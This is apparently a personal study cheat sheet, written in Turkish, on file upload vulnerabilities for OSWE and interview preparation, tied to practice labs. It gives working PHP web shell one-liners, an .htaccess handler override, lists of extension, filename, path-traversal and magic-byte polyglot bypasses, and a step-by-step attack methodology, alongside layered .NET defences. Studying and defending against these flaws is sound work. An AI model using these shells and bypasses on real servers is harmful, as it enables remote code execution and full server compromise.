# File Upload Vulnerabilities Cheat Sheet (OSWE odaklı + .NET secure code review)

> **Kural:** Upload'da validation zayıfsa → çalıştırılabilir dosya (web shell) yükle → sunucuda **RCE**. En tehlikeli upload zafiyeti. Savunma tek katman değil: uzantı allowlist + execute-suz klasör + webroot dışı + rastgele isim + içerik doğrulama.

---

## 0. Neden tehlikeli
Kullanıcı dosya yükleyip **sunucudan erişebiliyorsa** ve dosya **çalıştırılıyorsa** → web shell → RCE. Validation yoksa en hızlı tam ele geçirme.

---

## 1. Web shell temelleri
```php
<?php echo system($_GET['command']); ?>           <!-- ama çıktıyı 2 kez basabilir (aşağı bak) -->
<?php echo shell_exec($_GET['command']); ?>        <!-- temiz, tüm çıktıyı string döndürür -->
<?php echo file_get_contents('/home/carlos/secret'); ?>  <!-- direkt dosya oku -->
```
Erişim: `GET /files/avatars/shell.php?command=cat /home/carlos/secret`

### ⚠️ PHP exec fonksiyonları (MÜLAKAT SORUSU)
| Fonksiyon | Davranış |
|-----------|----------|
| `system()` | Çıktıyı **doğrudan basar** + **son satırı döndürür** → `echo system()` tek satırı **2 kez** basar! |
| `shell_exec()` | Tüm çıktıyı **string döndürür**, otomatik basmaz → `echo` ile tek sefer |
| `exec()` | Sadece **son satırı** döndürür |
| `passthru()` | Ham çıktıyı doğrudan basar (binary-safe) |
| `` `backtick` `` | shell_exec kısayolu |

---

## 2. Bypass teknikleri

### 2a. Content-Type bypass
Sunucu `Content-Type: image/jpeg` kontrol ediyorsa → Burp'te multipart'taki Content-Type'ı değiştir:
```
Content-Type: image/jpeg   (dosya .php olsa bile)
```
> Lab çözüldü: Content-Type restriction bypass.

### 2b. Extension blacklist bypass
Sunucu `.php`'yi engelliyorsa → alternatif çalıştırılabilir uzantılar:
```
.php5  .php4  .php3  .phtml  .phar  .pht  .phps  .pHp (case)
```

### 2c. Override server config (.htaccess)
`.php` bloklu ama `.htaccess` yükleyebiliyorsan → özel uzantıyı PHP olarak çalıştırt:
```apache
# .htaccess
AddType application/x-httpd-php .l33t
```
Sonra `shell.l33t` yükle → PHP gibi çalışır.

### 2d. Obfuscated extension
```
shell.php%00.jpg       (null byte — eski PHP/C: .jpg'yi kes)
shell.php.jpg          (çift uzantı — sunucu yanlış parse ederse)
shell.php.             (trailing nokta/boşluk)
shell.phP              (case)
shell.php%20 / %0a     (whitespace/newline)
exploit.asp;.jpg       (IIS semicolon)
```

### 2e. Path traversal in filename
Upload klasörü execute-suz ama başka yere yazabilirsen → dosya adında `../`:
```
filename=../shell.php     (üst dizine kaç, execute edilen yere yaz)
```
URL-encode gerekebilir: `..%2fshell.php`

### 2f. Content validation (magic bytes) bypass
Sunucu dosya **içeriğini** kontrol ediyorsa (resim mi) → başına magic byte ekle:
```
GIF89a;            (GIF magic bytes) + sonra <?php ... ?>
```
= **polyglot** (hem geçerli resim hem çalışan kod).

### 2g. Race condition
Dosya yüklenip **taranmadan önceki** kısa pencerede erişip çalıştır (Expert).

---

## 3. Preventing execution in user dirs
Bazı sunucular upload klasöründe script çalıştırmaz (savunma). Bypass: path traversal ile **execute edilen** klasöre yaz (2e), veya `.htaccess` ile config ez (2c).

---

## 4. .NET / secure code review (mülakat)

Riskli: `.aspx`/`.ashx`/`.asmx` upload'ı → server-side kod çalışır. `Request.Files` ile gelen dosyayı webroot'a yazmak.

**Fix (katmanlı — tek önlem yetmez):**
- **Uzantı allowlist** (blacklist değil — `.php5`/`.phtml` ile aşılır)
- **Content-Type + magic byte** doğrula (ama tek başına yetmez — polyglot)
- Dosyayı **webroot DIŞINDA** sakla, indirmeyi bir handler üzerinden yap
- Upload klasörünü **execute-suz** yap (IIS: handler mapping kaldır / `web.config`)
- **Rastgele dosya adı** ver (kullanıcı adını kullanma → path traversal/overwrite)
- Boyut limiti, AV tarama

**Mülakat cümlesi:** *"Validation'sız upload = RCE. Content-Type kolay bypass (header değiştir), extension blacklist alternatif uzantılarla (.phtml, .phar) aşılır. Doğru savunma katmanlı: uzantı allowlist + execute-suz klasör + webroot dışı saklama + rastgele isim + magic byte. Tek kontrole güvenmem."*

---

## 5. Metodoloji
1. Upload özelliğini bul (avatar, doküman, resim)
2. `.php` shell yükle → doğrudan çalıştı mı (validation yok)?
3. Engel varsa katmanı tespit et: Content-Type mı, uzantı mı, içerik mi?
   - Content-Type → header değiştir
   - Uzantı blacklist → `.phtml`/`.php5`/`.htaccess`
   - İçerik → magic byte / polyglot
4. Execute-suz klasör → path traversal ile execute edilen yere yaz
5. Yüklenen shell'e eriş → RCE

---

## Çözülen lab'lar
- Remote code execution via web shell upload (validation yok, direkt .php)
- Web shell upload via Content-Type restriction bypass (Content-Type → image/jpeg)

## Sıradaki
- [ ] Web shell upload via path traversal (`../` in filename)
- [ ] Web shell upload via extension blacklist bypass (.htaccess / .phtml)
- [ ] Web shell upload via obfuscated file extension (null byte / double ext)
- [ ] RCE via polyglot web shell upload (magic byte + kod)
- [ ] Web shell upload via race condition (Expert)